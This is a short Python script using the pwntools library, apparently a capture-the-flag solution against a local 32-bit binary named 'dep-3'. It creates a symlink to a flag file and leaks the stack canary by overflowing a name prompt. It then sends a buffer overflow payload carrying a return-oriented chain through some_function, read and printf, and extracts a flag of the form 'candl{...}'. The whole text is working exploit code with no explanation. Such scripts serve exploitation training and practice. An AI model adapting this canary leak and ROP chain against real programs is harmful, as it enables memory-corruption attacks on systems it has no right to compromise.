from pwn import *
import os, re

context.arch = "i386"

elf = ELF('./dep-3')

# Symbolic link for some_function()
if not os.path.exists('./a.txt'):
    os.symlink('flag', './a.txt')
io = process('./dep-3', env={"PATH" : ".:" + os.environ["PATH"]})

# Leak canary
io.sendafter(b"name:", b"A" * 133)
io.recvuntil(b"A" * 133)
canary = u32(b"\x00" + io.recv(3))
io.close()

# Use the ELF symbols to find functions
some_function = elf.symbols['some_function']
read_addr  = elf.symbols['read']
printf_addr = elf.symbols['printf']

io = process('./dep-3')
buf = 0xffffd100

payload = b"A" * 132 + p32(canary) + b"B" * 4
payload += p32(some_function)
payload += p32(read_addr)
payload += p32(printf_addr)

# Arguments for read()
payload += p32(3)
payload += p32(buf)
payload += p32(0x100)

io.sendlineafter(b"name:", payload)
sleep(0.5)
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
